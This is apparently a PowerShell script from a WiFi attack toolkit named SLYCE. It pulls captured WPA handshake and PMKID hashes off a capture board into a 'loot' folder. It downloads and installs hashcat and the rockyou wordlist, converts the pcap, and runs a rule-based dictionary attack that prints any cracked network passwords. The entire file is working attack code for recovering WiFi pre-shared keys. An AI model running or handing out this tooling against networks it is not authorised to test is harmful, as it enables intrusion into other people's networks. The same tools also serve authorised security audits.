<#
    SLYCE / crack.ps1
    Pulls the capture off the board and runs hashcat on it.

    .\crack.ps1
    .\crack.ps1 -Board 10.0.0.1 -Wordlist .\rockyou.txt -Rules best64
    .\crack.ps1 -FetchOnly        # just download cap.pcap + hashes.txt
#>
param(
    [string] $Board = "10.0.0.1",
    [string] $Wordlist = "",
    [string] $Rules = "best64",
    [switch] $FetchOnly,
    [switch] $Force
)

$ErrorActionPreference = "Stop"
$root  = Split-Path -Parent $MyInvocation.MyCommand.Path
$repo  = Split-Path -Parent $root
$tools = Join-Path $repo "tools"
$out   = Join-Path $root "loot"
New-Item -ItemType Directory -Force $out | Out-Null

function Step($m) { Write-Host "==> $m" -ForegroundColor Cyan }

# ---------------------------------------------------------------- fetch
Step "fetching capture from $Board"
$ok = $false
try {
    Invoke-WebRequest "http://$Board/cap.pcap"    -OutFile (Join-Path $out "cap.pcap")    -TimeoutSec 30
    $ok = $true
} catch { Write-Host "    no pcap: $_" }
try {
    Invoke-WebRequest "http://$Board/hashes.txt"  -OutFile (Join-Path $out "22000.txt")   -TimeoutSec 30
} catch { Write-Host "    no hashes.txt" }

$hashFile = Join-Path $out "22000.txt"
if (-not (Test-Path $hashFile) -or (Get-Item $hashFile).Length -lt 10) {
    throw "no hash lines on the board. run pmkid / hs first."
}
Write-Host ("    {0} lines" -f (Get-Content $hashFile | Where-Object { $_ }).Count)

if ($FetchOnly) { Step "done"; exit 0 }

# ---------------------------------------------------------------- hashcat
$hcDir = Join-Path $tools "hashcat"
if (-not (Test-Path (Join-Path $hcDir "hashcat.exe"))) {
    Step "installing hashcat (one time, 30 MB)"
    $zip = Join-Path $tools "hashcat.7z"
    Invoke-WebRequest "https://hashcat.net/files/hashcat-6.2.6.7z" -OutFile $zip
    $sevenZip = "C:\Program Files\7-Zip\7z.exe"
    if (-not (Test-Path $sevenZip)) {
        Invoke-WebRequest "https://www.7-zip.org/a/7zr.exe" -OutFile (Join-Path $tools "7zr.exe")
        $sevenZip = Join-Path $tools "7zr.exe"
    }
    & $sevenZip x $zip "-o$tools" -y | Out-Null
    $inner = Get-ChildItem $tools -Directory | Where-Object { $_.Name -like "hashcat-*" } | Select-Object -First 1
    if ($inner) { Move-Item $inner.FullName $hcDir -Force }
}

$hc = Join-Path $hcDir "hashcat.exe"

# ---------------------------------------------------------------- wordlist
if (-not $Wordlist) {
    $Wordlist = Join-Path $hcDir "rockyou.txt"
    if (-not (Test-Path $Wordlist)) {
        Step "downloading rockyou.txt (133 MB)"
        Invoke-WebRequest "https://github.com/brannondorsey/naive-hashcat/releases/download/data/rockyou.txt" -OutFile $Wordlist
    }
}
if (-not (Test-Path $Wordlist)) { throw "wordlist not found: $Wordlist" }

# ---------------------------------------------------------------- convert pcap too
$hcxd = Join-Path $tools "hcxtools"
if (-not (Test-Path $hcxd)) {
    Step "note: drop hcxpcaptool/hcxpcapngtool in tools\hcxtools to also convert the pcap"
} else {
    $conv = Get-ChildItem $hcxd -Filter "hcxpcapngtool.exe" -Recurse -ErrorAction SilentlyContinue | Select-Object -First 1
    if ($conv) {
        & $conv.FullName -o (Join-Path $out "pcap.22000") (Join-Path $out "cap.pcap") 2>$null | Out-Null
        if (Test-Path (Join-Path $out "pcap.22000")) {
            Get-Content (Join-Path $out "pcap.22000") | Add-Content $hashFile
        }
    }
}

# ---------------------------------------------------------------- crack
$pot = Join-Path $out "slyce.pot"
$ruleFile = Join-Path $hcDir "rules\$Rules.rule"
$args = @("-m", "22000", "-a", "0", $hashFile, $Wordlist,
          "--potfile-path", $pot, "-w", "3", "--force")
if (Test-Path $ruleFile) { $args = @("-m","22000","-a","0",$hashFile,$Wordlist,"-r",$ruleFile,"--potfile-path",$pot,"-w","3","--force") }

Step "cracking with hashcat (m=22000, rules=$Rules)"
& $hc @args

Step "result"
$shown = & $hc -m 22000 $hashFile --show --potfile-path $pot
if ($shown) {
    $shown | ForEach-Object {
        $parts = $_ -split ":", 2
        Write-Host ("    PSK: " + $parts[1]) -ForegroundColor Green
    }
} else {
    Write-Host "    nothing yet - bigger wordlist, or let it run with -Force"
}
